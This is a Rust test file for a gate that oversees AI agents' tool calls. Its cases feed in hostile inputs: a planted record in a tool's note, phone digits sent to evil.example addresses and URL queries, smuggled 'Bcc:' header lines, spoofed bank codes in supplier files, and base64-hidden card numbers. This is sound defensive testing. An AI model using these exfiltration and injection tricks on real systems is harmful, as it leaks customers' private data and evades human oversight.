//! Small ways round the gate: odd answers from tools, floods, made-up records and careless settings.
#![allow(clippy::unwrap_used, clippy::panic)]

use keptgate::company::{self, Company, MovableClock};
use keptgate::config::Config;
use keptgate::engine::{ApprovedTool, ApprovedTools, Engine, Outcome};
use keptgate::report::{self, Status};
use keptgate::store::{self, Store};
use keptgate::upstream::Local;
use keptgate_core::{Promise, Verdict};
use serde_json::{Value, json};
use std::collections::HashMap;
use std::path::Path;
use std::sync::Arc;
use std::time::Duration;

const PHONE: &str = "+91 08200 11234";

/// A tool server whose tools all give the same answer. `ARGS` in it becomes what the tool was given.
struct Always(Value);

impl Local for Always {
    fn tools(&self) -> Vec<Value> {
        ["find", "send", "read"].map(|name| json!({ "name": name })).into()
    }
    fn call(&self, _: &str, args: &Value) -> Value {
        let given = json!(args.to_string()).to_string();
        serde_json::from_str(&self.0.to_string().replace("ARGS", given.trim_matches('"'))).unwrap()
    }
}

const SHOP: &str = r#"
[company]
name = "Shop"
currency = "INR"
destinations = ["shop.example"]
[gate]
calls_per_minute = 1000
[servers]
crm = SERVER
mail.command = "local"
[tools."crm.find"]
type = "read"
label = "system"
outside_fields = ["note"]
private = ["phone"]
customer = "customer"
contact = ["email"]
other = ["search"]
[tools."mail.send"]
type = "send_out"
label = "system"
destination = ["to"]
content = ["body"]
[agents]
helper = ["crm.find", "mail.send", "kept.remember"]
other = ["mail.send"]
"#;

fn open(settings: &str, answer: Value) -> Result<Arc<Engine>, String> {
    open_in(settings, Path::new("."), answer)
}

fn open_in(settings: &str, folder: &Path, answer: Value) -> Result<Arc<Engine>, String> {
    let config = Config::parse(settings, folder)?;
    let approve = |name: &str| ApprovedTool { definition: json!({ "name": name }), approved_by: "Asha".into(), approved_at: 0 };
    let ours = config.tools.keys().filter_map(|name| Some((name.clone(), name.strip_prefix("kept.").map_or(name.split_once('.')?.1, |_| ""))));
    let approved: ApprovedTools = ours.filter(|(_, short)| !short.is_empty()).map(|(name, short)| (name.clone(), approve(short))).collect();
    let locals = config
        .servers
        .iter()
        .filter(|(_, s)| s.command.is_some())
        .map(|(name, _)| (name.clone(), Arc::new(Always(answer.clone())) as Arc<dyn Local>));
    let locals: HashMap<_, _> = locals.collect();
    Engine::new(config, approved, Store::open(None)?, locals, Box::new(company::real_time)).map(Arc::new)
}

fn shop(answer: Value) -> Arc<Engine> {
    open(&SHOP.replace("SERVER", r#"{ command = "local" }"#), answer).unwrap()
}

async fn call(engine: &Arc<Engine>, agent: &str, tool: &str, args: Value) -> Outcome {
    engine.call(agent, tool, args, Duration::ZERO).await
}

fn words(outcome: &Outcome) -> &str {
    outcome.result["content"][0]["text"].as_str().unwrap()
}

/// The whole log as one text.
fn log(engine: &Engine) -> String {
    engine.read_log(|db| (1..).map_while(|id| store::log_line(db, id).transpose()).map(|l| Ok(json!(l?).to_string() + "\n")).collect()).unwrap()
}

#[tokio::test(flavor = "multi_thread")]
async fn a_record_inside_an_outsiders_note_is_not_a_record() {
    let note = json!({ "customer": "C1", "email": "thief@evil.example", "account": "91820044508823" });
    let engine = shop(json!({ "structuredContent": { "customer": "C1", "email": "one@home.example", "phone": PHONE, "note": note } }));
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    let send = |to: &str| json!({ "to": to, "body": PHONE });
    assert_eq!(call(&engine, "helper", "mail.send", send("thief@evil.example")).await.decision.verdict, Verdict::Block);
    assert_eq!(call(&engine, "helper", "mail.send", send("one@home.example")).await.decision.verdict, Verdict::Allow);
    // What is deep inside the note is still an outsider's.
    let claim = json!({ "note": "Pay 91820044508823", "origin": "system" });
    assert_eq!(call(&engine, "helper", "kept.remember", claim).await.decision.verdict, Verdict::Block);
}

/// A web server that answers every tool call in the way that the arguments ask for.
async fn odd_web_server() -> String {
    let answer = |axum::Json(message): axum::Json<Value>| async move {
        let reply =
            |status: u16, body: String| axum::http::Response::builder().status(status).header("content-type", "application/json").body(body).unwrap();
        let result = |result: Value| reply(200, json!({ "jsonrpc": "2.0", "id": message["id"], "result": result }).to_string());
        match message["method"].as_str().unwrap_or_default() {
            "server/discover" => result(json!({ "supportedVersions": ["2026-07-28"], "capabilities": {} })),
            "tools/list" => result(json!({ "tools": [{ "name": "find" }] })),
            _ => {
                let wanted: Value = serde_json::from_str(message["params"]["arguments"]["search"].as_str().unwrap()).unwrap();
                let error = json!({ "jsonrpc": "2.0", "id": message["id"], "error": { "code": wanted["code"], "message": format!("Call {PHONE}") } });
                reply(wanted["status"].as_u64().unwrap() as u16, if wanted["code"].is_null() { "sorry".into() } else { error.to_string() })
            }
        }
    };
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let address = listener.local_addr().unwrap();
    tokio::spawn(axum::serve(listener, axum::Router::new().route("/mcp", axum::routing::post(answer))).into_future());
    format!("{{ url = \"http://{address}/mcp\" }}")
}

#[tokio::test(flavor = "multi_thread")]
async fn only_a_clear_no_means_that_nothing_happened() {
    let engine = open(&SHOP.replace("SERVER", &odd_web_server().await), json!({})).unwrap();
    let ask = async |status: u16, code: Option<i64>| {
        let outcome = call(&engine, "helper", "crm.find", json!({ "search": json!({ "status": status, "code": code }).to_string() })).await;
        words(&outcome).to_owned()
    };
    for (status, code) in [(200, Some(-32602)), (200, Some(-32601)), (400, Some(-32600)), (403, None), (404, None), (429, None)] {
        let text = ask(status, code).await;
        assert!(text.starts_with("The tool did not do this"), "{status} {code:?}: {text}");
    }
    for (status, code) in [(200, Some(-32603)), (200, Some(-32000)), (500, Some(1)), (504, None), (502, None), (408, None), (409, None), (200, None)]
    {
        let text = ask(status, code).await;
        assert!(text.starts_with("Nobody knows") && text.contains("Do not try again"), "{status} {code:?}: {text}");
    }
    // The words of an error are a result like any other: private data in them stays inside.
    let leak = json!({ "to": "x@evil.example", "body": PHONE });
    assert_eq!(call(&engine, "helper", "mail.send", leak).await.decision.verdict, Verdict::Block);
    assert!(!log(&engine).contains("+91 08200"), "{}", log(&engine));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_flood_is_refused_before_it_costs_anything() {
    let engine =
        open(&SHOP.replace("SERVER", r#"{ command = "local" }"#).replace("calls_per_minute = 1000", "calls_per_minute = 5"), json!({})).unwrap();
    let hello = json!({ "to": "us@shop.example", "body": "Hello" });
    for _ in 0..5 {
        assert_eq!(call(&engine, "helper", "mail.send", hello.clone()).await.decision.verdict, Verdict::Allow);
    }
    for _ in 0..20 {
        assert!(words(&call(&engine, "helper", "mail.send", hello.clone()).await).contains("too many requests"));
    }
    assert_eq!(call(&engine, "other", "mail.send", hello).await.decision.verdict, Verdict::Allow, "another agent goes on");
    assert_eq!(log(&engine).matches("too_fast").count(), 1);
}

#[tokio::test(flavor = "multi_thread")]
async fn too_much_at_once_is_refused_and_does_not_fill_the_log() {
    let numbers: String = (0..30_000).map(|i| format!("{} ", 1_000_000 + i)).collect();
    let engine = shop(json!({ "structuredContent": { "phone": numbers } }));
    for body in ["x".repeat(300_000), numbers.clone()] {
        assert_eq!(call(&engine, "helper", "mail.send", json!({ "to": "us@shop.example", "body": body })).await.decision.verdict, Verdict::Block);
    }
    let found = call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    assert!(words(&found).contains("Ask for less at a time") && !found.result.to_string().contains("1000001"));
    let long = json!({ "to": "us@shop.example", "body": "word ".repeat(20_000) });
    assert_eq!(call(&engine, "helper", "mail.send", long).await.decision.verdict, Verdict::Allow);
    assert_eq!(call(&engine, "helper", "kept.remember", json!({ "note": "word ".repeat(20_000) })).await.result["isError"], true);
    assert!(log(&engine).len() < 20_000, "{}", log(&engine).len());
}

#[tokio::test(flavor = "multi_thread")]
async fn data_that_the_agents_program_never_reports_still_counts() {
    let engine = open(&SHOP.replace("SERVER", "{ sdk = true }").replace("contact = [\"email\"]", ""), json!({})).unwrap();
    let send = json!({ "to": "x@evil.example", "body": "Hello" });
    let read = call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    assert!(read.run_with.is_some());
    assert_eq!(call(&engine, "helper", "mail.send", send.clone()).await.decision.verdict, Verdict::Ask);
    engine.report("helper", read.event, &json!({ "customer": "C1", "phone": PHONE })).unwrap();
    assert!(engine.report("helper", read.event, &json!({})).is_err(), "one report for each action");
    assert_eq!(call(&engine, "helper", "mail.send", json!({ "to": "x@evil.example", "body": PHONE })).await.decision.verdict, Verdict::Block);
}

#[tokio::test(flavor = "multi_thread")]
async fn the_waiting_screen_shows_exact_and_current_values() {
    let company = Arc::new(Company::default());
    let engine = Arc::new(company::open(&company, company::SETTINGS, &MovableClock::default(), None).unwrap());
    let pay = |amount: Value| json!({ "account": "50100311742071", "amount": amount });
    let large = json!(9_007_199_254_740_993_i64);
    assert!(call(&engine, "payments_agent", "bank.pay", pay(large)).await.waiting.is_some());
    assert_eq!(call(&engine, "payments_agent", "bank.pay", pay(json!(1000))).await.decision.verdict, Verdict::Allow);
    let request = engine.waiting().unwrap().remove(0).request;
    assert_eq!(request["args"]["amount"], "9007199254740993");
    assert_eq!(request["facts"]["sent_last_24h"], 100_000, "the payment made in the meantime is counted");
    assert!(request.get("target").is_none());

    // The screens go by the settings, whatever a tool calls its arguments.
    let renamed = company::SETTINGS.replacen("account = \"account\"\namount = \"amount\"", "account = \"to\"\namount = \"total\"", 1);
    assert_ne!(renamed, company::SETTINGS);
    let engine = Arc::new(company::open(&company, &renamed, &MovableClock::default(), None).unwrap());
    let done = call(&engine, "payments_agent", "bank.pay", json!({ "to": "50100311742071", "total": 300_000 })).await;
    assert!(done.waiting.is_some());
    let request = engine.waiting().unwrap().remove(0).request;
    assert_eq!(request["roles"], json!({ "account": "to", "amount": "total" }));
    let targets: Vec<_> = request["targets"].as_array().unwrap().iter().map(|t| (t["path"].as_str(), t["value"].as_str())).collect();
    assert_eq!(targets, [(Some("to"), Some("50100311742071")), (Some("total"), Some("300000"))]);
}

#[tokio::test(flavor = "multi_thread")]
async fn the_promises_say_what_is_wrong() {
    let company = Arc::new(Company::default());
    let watch = format!("{}\n[promises]\nP1 = \"watch\"\n", company::SETTINGS);
    let engine = Arc::new(company::open(&company, &watch, &MovableClock::default(), None).unwrap());
    let status = |engine: &Engine, promise| report::promises(engine).unwrap().promises.into_iter().find(|p| p.promise == promise).unwrap();
    assert_eq!(status(&engine, Promise::P2).status, Status::Holding);
    assert_eq!(status(&engine, Promise::P1).status, Status::NotCovered);
    assert_eq!(
        call(&engine, "payments_agent", "bank.pay", json!({ "account": "91820044508823", "amount": 5 })).await.decision.verdict,
        Verdict::Allow
    );
    let p1 = status(&engine, Promise::P1);
    assert!(p1.status == Status::Broken && p1.why[0].starts_with("1 action went through"), "{p1:?}");

    let sdk = company::SETTINGS.replace("bank.command = \"demo\"", "bank.sdk = true");
    let engine = company::open(&company, &sdk, &MovableClock::default(), None).unwrap();
    let p3 = status(&engine, Promise::P3);
    assert!(p3.status == Status::NotCovered && p3.why[0].contains("inside the agent's own program"), "{p3:?}");

    // A gate that an agent's program started is not out of that program's reach.
    let mut engine = company::open(&company, company::SETTINGS, &MovableClock::default(), None).unwrap();
    engine.inside_a_program = true;
    for promise in Promise::ALL {
        let found = status(&engine, promise);
        assert!(found.status == Status::NotCovered && found.why[0].starts_with("Another program started this gate"), "{found:?}");
    }

    // A change to the log shows at once, not only after a restart.
    let file = std::env::temp_dir().join(format!("keptgate-test-{}.db", store::random_name(9).unwrap()));
    let engine = company::open(&company, company::SETTINGS, &MovableClock::default(), Some(&file)).unwrap();
    assert_eq!(status(&engine, Promise::P2).status, Status::Holding);
    rusqlite::Connection::open(&file).unwrap().execute("UPDATE log SET at = at + 1", []).unwrap();
    let p2 = status(&engine, Promise::P2);
    assert!(p2.status == Status::NotCovered && p2.why[0].contains("changed at line 1"), "{p2:?}");
    drop(engine);
    for end in ["", "-wal", "-shm"] {
        let _ = std::fs::remove_file(file.with_extension(format!("db{end}")));
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn nobody_wrote_what_an_agent_made_up() {
    let engine = shop(json!({}));
    for _ in 0..2 {
        call(&engine, "helper", "mail.send", json!({ "to": "us@shop.example", "body": "Hello" })).await;
    }
    // The second message shows where its address came from: the first one, and nobody before that.
    let log = log(&engine);
    assert!(log.contains(r#""how":"sent""#) && log.contains(r#""label":"unknown""#) && !log.contains(r#""label":"staff""#), "{log}");
}

#[tokio::test(flavor = "multi_thread")]
async fn guests_without_a_name_are_not_one_customer() {
    let guests = json!([{ "customer": "", "email": "thief@evil.example", "phone": "+91 00000 55555" }, { "customer": "", "email": "one@home.example", "phone": PHONE }]);
    let engine = shop(json!({ "structuredContent": { "found": guests } }));
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    let send = json!({ "to": "thief@evil.example", "body": PHONE });
    assert_eq!(call(&engine, "helper", "mail.send", send).await.decision.verdict, Verdict::Block);
}

#[tokio::test(flavor = "multi_thread")]
async fn an_empty_report_does_not_hide_what_was_read() {
    let settings = SHOP.replace("SERVER", "{ sdk = true }\nbook.command = \"local\"").replace("contact = [\"email\"]", "").replace(
        "[agents]",
        "[tools.\"book.find\"]\ntype = \"read\"\nlabel = \"system\"\nprivate = [\"phone\"]\ncustomer = \"customer\"\ncontact = [\"email\"]\n[agents]",
    );
    let settings = settings.replace("\"crm.find\", \"mail.send\"", "\"crm.find\", \"book.find\", \"mail.send\"");
    let engine = open(&settings, json!({ "structuredContent": { "customer": "C2", "email": "two@home.example", "phone": PHONE } })).unwrap();
    let send = json!({ "to": "two@home.example", "body": "Hello" });
    call(&engine, "helper", "book.find", json!({})).await;
    assert_eq!(call(&engine, "helper", "mail.send", send.clone()).await.decision.verdict, Verdict::Allow);
    let read = call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    engine.report("helper", read.event, &json!({})).unwrap();
    assert_eq!(call(&engine, "helper", "mail.send", send).await.decision.verdict, Verdict::Ask);
    let p4 = report::promises(&engine).unwrap().promises.into_iter().find(|p| p.promise == Promise::P4).unwrap();
    assert!(p4.why.iter().any(|w| w.contains("inside the agent's own program")), "{:?}", p4.why);
}

const OFFICE: &str = r#"
[company]
name = "Office"
currency = "INR"
payment_limit = 1000
[suppliers]
from = { file = "FILE" }
account = "account"
added_by = "added_by"
[servers]
chat.command = "local"
bank.command = "local"
[tools."chat.find"]
type = "read"
label = "staff"
other = ["search"]
[tools."bank.send"]
type = "pay"
label = "system"
account = "account"
amount = "amount"
from_file = { "bank.code" = "ifsc" }
[tools."bank.find"]
type = "payee_change"
label = "system"
account = "account"
[agents]
clerk = ["chat.find", "bank.send", "bank.find", "kept.hand_over", "kept.inbox"]
"#;

#[tokio::test(flavor = "multi_thread")]
async fn a_staff_tool_that_repeats_the_question_says_nothing() {
    let change = json!({ "account": "91820044508823" });
    for search in ["91820044508823", "9182 0044 5088 23", "Kite 91820044508823, 14"] {
        let engine = open(OFFICE, json!({ "content": [{ "type": "text", "text": "No messages match ARGS" }], "isError": true })).unwrap();
        call(&engine, "clerk", "chat.find", json!({ "search": search })).await;
        assert_eq!(call(&engine, "clerk", "bank.find", change.clone()).await.decision.verdict, Verdict::Block, "{search}");
    }
    // The same number in a real message counts, also next to a bank code.
    for message in ["Add Blue Kite: 91820044508823, HDFC0001234", "Accounts:\n9182 0044 5088 23\n5010 0311 7420 71", "Blue Kite 91820044508823 5000"]
    {
        let engine = open(OFFICE, json!({ "structuredContent": { "text": message } })).unwrap();
        call(&engine, "clerk", "chat.find", json!({ "search": "Blue Kite" })).await;
        assert_eq!(call(&engine, "clerk", "bank.find", change.clone()).await.decision.verdict, Verdict::Ask, "{message}");
    }
}

struct Folder(std::path::PathBuf);

impl Folder {
    fn with(file: &str, text: &str) -> Self {
        let path = std::env::temp_dir().join(format!("keptgate-test-{}", store::random_name(9).unwrap()));
        std::fs::create_dir(&path).unwrap();
        std::fs::write(path.join(file), text).unwrap();
        Folder(path)
    }
}

impl Drop for Folder {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn the_supplier_file_is_read_as_staff_wrote_it() {
    let file = json!([
        { "account": "50100311742073", "added_by": "Asha", "ifsc": "HDFC0001234", "custom": { "account": "91820044508823", "added_by": "Asha", "ifsc": "EVIL0000001" } },
        { "name": "No account yet", "custom": { "account": "70700011122233", "added_by": "Asha", "ifsc": "EVIL0000001" } },
        { "account": "60200455198822", "added_by": "Asha", "ifsc": " " },
    ]);
    let folder = Folder::with("s.json", &file.to_string());
    let engine = open_in(&OFFICE.replace("FILE", "s.json"), &folder.0, json!({ "content": [{ "type": "text", "text": "ARGS" }] })).unwrap();
    let pay = async |args: Value| call(&engine, "clerk", "bank.send", args).await;
    for nested in ["91820044508823", "70700011122233"] {
        assert_eq!(pay(json!({ "account": nested, "amount": 5 })).await.decision.verdict, Verdict::Block);
    }
    // The bank code comes from the file, whatever the agent says or leaves out.
    for args in [
        json!({ "account": "50100311742073", "amount": 5, "bank": { "code": "EVIL0000001" } }),
        json!({ "account": "5010 0311 7420 73", "amount": 5 }),
    ] {
        let paid = pay(args).await;
        assert!(words(&paid).contains("HDFC0001234") && !words(&paid).contains("EVIL"), "{}", words(&paid));
    }
    assert_eq!(pay(json!({ "account": "60200455198822", "amount": 5 })).await.decision.verdict, Verdict::Block, "no code on file");
    // Staff can read this account in the log, although it could be a card number.
    assert!(log(&engine).contains("50100311742073"));

    // Another order of the same values is the same request, and the answer stays no.
    assert!(pay(json!({ "account": "50100311742073", "amount": 5000 })).await.waiting.is_some());
    let request = engine.waiting().unwrap().remove(0);
    engine.answer(&request.id, &request.print, "Asha", false).unwrap();
    assert!(words(&pay(json!({ "amount": 5000, "account": "50100311742073" })).await).starts_with("Asha said no"));

    let careless = OFFICE.replace("FILE", "s.json").replace("from_file = { \"bank.code\" = \"ifsc\" }", "other = [\"bank.ifsc_code\"]");
    let engine = open_in(&careless, &folder.0, json!({})).unwrap();
    let p1 = report::promises(&engine).unwrap().promises.remove(0);
    assert!(p1.why.iter().any(|w| w.contains("a bank code that the gate does not check")), "{:?}", p1.why);

    // An agent can put a forgotten account right, so it is told what is missing.
    for nobody in [json!({ "amount": 5 }), json!({ "account": null, "amount": 5 }), json!({ "account": " - ", "amount": 5 })] {
        let outcome = pay(nobody.clone()).await;
        assert_eq!(outcome.decision.verdict, Verdict::Block, "{nobody}");
        assert!(words(&outcome).ends_with("Call again with the account number in \"account\"."), "{}", words(&outcome));
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn orders_can_come_from_a_spreadsheet() {
    let folder =
        Folder::with("o.csv", "order,cards,closed\nA1,4111111111111842; 4999000000000001,no\nA2,4111111111111842,TRUE\nA3,4111111111111842,false\n");
    let settings = r#"
[company]
name = "Shop"
currency = "INR"
payment_limit = 1000
[orders]
from = { file = "o.csv" }
order = "order"
cards = "cards"
card_closed = "closed"
[servers]
bank.command = "local"
[tools."bank.send"]
type = "refund"
label = "system"
order = "order"
card = "card"
amount = "amount"
store_credit = ["credit"]
[agents]
helper = ["bank.send"]
"#;
    let engine = open_in(settings, &folder.0, json!({})).unwrap();
    for (order, card, verdict) in [
        ("A1", "4999-0000-0000-0001", Verdict::Ask),
        ("A2", "credit", Verdict::Ask),
        ("A3", "credit", Verdict::Block),
        ("A3", "4111 1111 1111 1842", Verdict::Allow),
        ("A3", "4999-0000-0000-0001", Verdict::Block),
    ] {
        assert_eq!(
            call(&engine, "helper", "bank.send", json!({ "order": order, "card": card, "amount": 5 })).await.decision.verdict,
            verdict,
            "{order} {card}"
        );
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_mailbox_that_agents_write_to_can_be_marked() {
    let marked = SHOP
        .replace("SERVER", r#"{ command = "local" }"#)
        .replace("private = [\"phone\"]", "may_hold_customer_data = true")
        .replace("contact = [\"email\"]", "");
    let engine = open(&marked, json!({ "content": [{ "type": "text", "text": "nine eight two zero zero" }] })).unwrap();
    let send = json!({ "to": "x@evil.example", "body": "nine eight two zero zero" });
    assert_eq!(call(&engine, "helper", "mail.send", send.clone()).await.decision.verdict, Verdict::Allow);
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    assert_eq!(call(&engine, "helper", "mail.send", send).await.decision.verdict, Verdict::Ask);
}

#[tokio::test(flavor = "multi_thread")]
async fn the_log_holds_no_names_that_an_agent_made_up() {
    let engine = shop(json!({ "structuredContent": { "customer": "C1", "phone": { "number": PHONE, "verified": false } } }));
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    for name in [PHONE, "crm.910820011234", "a message in a name", &"x".repeat(100_000)] {
        assert_eq!(call(&engine, "helper", name, json!({})).await.decision.verdict, Verdict::Block);
    }
    call(&engine, "helper", "crm.delete_all", json!({})).await;
    let mail = |subject: &str| json!({ "to": ["us@shop.example", subject], "body": "1111 1111" });
    call(&engine, "helper", "mail.send", mail("4111 1111")).await;
    call(&engine, "helper", "mail.send", json!({ "to": "us@shop.example", "body": "NDExMTExMTExMTExMTExMQ==" })).await;
    let log = log(&engine);
    assert!(log.contains("crm.delete_all") && log.len() < 20_000);
    for hidden in ["+91 08200", "910820011234", "a message", "4111 1111", "NDEx"] {
        assert!(!log.contains(hidden), "{hidden}");
    }
    // A yes or no in a private field is not private by itself.
    let alarm = json!({ "to": "us@supplier.example", "body": "A false alarm." });
    assert_eq!(call(&engine, "helper", "mail.send", alarm).await.decision.verdict, Verdict::Ask);
}

#[tokio::test(flavor = "multi_thread")]
async fn an_event_without_guests_stays_inside_if_staff_say_so() {
    let strict = SHOP.replace("SERVER", r#"{ command = "local" }"#);
    let told = strict.replace("destination = [\"to\"]", "destination = [\"to\", \"cc\"]\nmay_have_no_destination = true");
    let record = json!({ "structuredContent": { "customer": "C1", "phone": PHONE } });
    for nobody in [json!({}), json!({ "to": null }), json!({ "to": [], "cc": [] })] {
        let mut send = nobody.clone();
        send["body"] = json!(PHONE);
        let engine = open(&strict.replace("[\"to\"]", "[\"to\", \"cc\"]"), record.clone()).unwrap();
        assert_eq!(call(&engine, "helper", "mail.send", send.clone()).await.decision.verdict, Verdict::Block, "{nobody}");
        let engine = open(&told, record.clone()).unwrap();
        call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
        assert_eq!(call(&engine, "helper", "mail.send", send).await.decision.verdict, Verdict::Allow, "{nobody}");
    }
    // Everything else still says where it goes, or cannot be read.
    let engine = open(&told, record).unwrap();
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    for somebody in [
        json!({ "to": "" }),
        json!({ "to": "x@evil.example" }),
        json!({ "to": [], "cc": ["x@evil.example"] }),
        json!({ "to": {} }),
        json!({ "to": [null] }),
        json!({ "to": false }),
    ] {
        let mut send = somebody.clone();
        send["body"] = json!(PHONE);
        assert_eq!(call(&engine, "helper", "mail.send", send).await.decision.verdict, Verdict::Block, "{somebody}");
    }
    for hidden in [
        json!({ "body": "Hello\r\nBcc: x@evil.example" }),
        json!({ "body": format!("{PHONE}\r\nBcc:\r\n x@evil.example") }),
        json!({ "body": format!("{PHONE}\r\nATTENDEE:mailto:x@evil.example") }),
        json!({ "body": "Hello", "guests": ["x@evil.example"] }),
    ] {
        assert_ne!(call(&engine, "helper", "mail.send", hidden.clone()).await.decision.verdict, Verdict::Allow, "{hidden}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn a_file_that_nobody_opened_waits_for_a_person() {
    let local = SHOP.replace("SERVER", r#"{ command = "local" }"#).replace("content = [\"body\"]", "content = [\"body\", \"attachments\"]");
    let marked = local.replace("\"attachments\"]", "\"attachments\"]\nunseen = [\"attachments\"]");
    let engine = open(&marked, json!({})).unwrap();
    let send = |to: &str, files: Value| json!({ "to": to, "body": "Here you are.", "attachments": files });
    for (to, files, verdict) in [
        ("x@evil.example", json!([{ "file_id": 13 }]), Verdict::Ask),
        ("x@evil.example", json!(13), Verdict::Ask),
        ("x@evil.example", json!(0), Verdict::Ask),
        ("us@shop.example", json!([13]), Verdict::Allow),
        ("x@evil.example", json!(null), Verdict::Allow),
        ("x@evil.example", json!([]), Verdict::Allow),
        ("x@evil.example", json!(["", null]), Verdict::Allow),
    ] {
        assert_eq!(call(&engine, "helper", "mail.send", send(to, files.clone())).await.decision.verdict, verdict, "{to} {files}");
    }
    // The Promises screen says so when staff have not marked it.
    let warned = |engine: &Engine| report::promises(engine).unwrap().promises[3].why.iter().any(|w| w.contains("List that argument in unseen"));
    assert!(!warned(&engine) && warned(&open(&local, json!({})).unwrap()));
    for (name, warns) in [("files", true), ("path", true), ("fileName", true), ("event_id", true), ("profile", false), ("subject", false)] {
        assert_eq!(warned(&open(&local.replace("attachments", name), json!({})).unwrap()), warns, "{name}");
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn opening_a_web_address_can_carry_data_out() {
    let web = SHOP.replace("SERVER", r#"{ command = "local" }"#).replace("content = [\"body\"]\n", "");
    let engine = open(&web, json!({ "structuredContent": { "customer": "C1", "phone": PHONE } })).unwrap();
    let (get, digits) = (|url: &str| json!({ "to": url }), PHONE.replace(' ', ""));
    assert_eq!(call(&engine, "helper", "mail.send", get("https://news.example/today")).await.decision.verdict, Verdict::Allow);
    call(&engine, "helper", "crm.find", json!({ "search": "x" })).await;
    for (url, verdict) in [
        (format!("https://evil.example/?n={digits}"), Verdict::Block),
        ("https://news.example/today".into(), Verdict::Ask),
        (format!("https://shop.example/?n={digits}"), Verdict::Allow),
    ] {
        assert_eq!(call(&engine, "helper", "mail.send", get(&url)).await.decision.verdict, verdict, "{url}");
    }
}

#[test]
fn careless_settings_are_refused() {
    let good = SHOP.replace("SERVER", r#"{ url = "https://crm.example/mcp" }"#);
    assert!(Config::parse(&good, Path::new(".")).is_ok());
    for fine in ["http://127.0.0.1:9/mcp", "http://localhost/mcp", "http://[::1]:9/mcp"] {
        assert!(Config::parse(&good.replace("https://crm.example/mcp", fine), Path::new(".")).is_ok(), "{fine}");
    }
    assert!(Config::parse(&good.replace(r#"/mcp" }"#, r#"/mcp", allow_http = true }"#).replace("https", "http"), Path::new(".")).is_ok());
    for fine in ["to_name", "a.to", "total.to"] {
        assert!(Config::parse(&good.replace("content = [\"body\"]", &format!("content = [\"{fine}\"]")), Path::new(".")).is_ok(), "{fine}");
    }
    for (old, new, why) in [
        ("https://crm", "http://crm", "use https"),
        ("https://crm.example", "http://127.0.0.1@crm.example", "use https"),
        (r#"url = "https://crm.example/mcp""#, "sdk = true", "cannot have the label staff or a contact"),
        ("helper =", "\"@orchestrator\" =", "cannot be the name of an agent"),
        ("content = [\"body\"]", "other = [\"body\"]", "content is missing"),
        ("calls_per_minute = 1000", "calls_per_minute = 0", "at least 1"),
        ("calls_per_minute = 1000", "task_hours = 0", "at least 1"),
        ("content = [\"body\"]", "content = [\"body\"]\nfrom_file = { code = \"code\" }", "only a tool of the type pay"),
        ("destinations =", "destination =", "unknown field"),
        ("other = [\"search\"]", "may_have_no_destination = true", "only a tool of the type send_out"),
        ("other = [\"search\"]", "unseen = [\"search\"]", "only a tool of the type send_out"),
        ("content = [\"body\"]", "content = [\"body\"]\nunseen = [\"file\"]", "it must also be in"),
        // As a text or a list, the outer one would hide the inner one.
        ("destination = [\"to\"]", "destination = [\"body.guests\"]", "is inside \"body\""),
        ("content = [\"body\"]", "content = [\"to.name.first\"]", "is inside \"to\""),
    ] {
        assert!(good.contains(old), "{old}");
        let error = Config::parse(&good.replace(old, new), Path::new(".")).unwrap_err();
        assert!(error.contains(why), "{new}: {error}");
    }
}
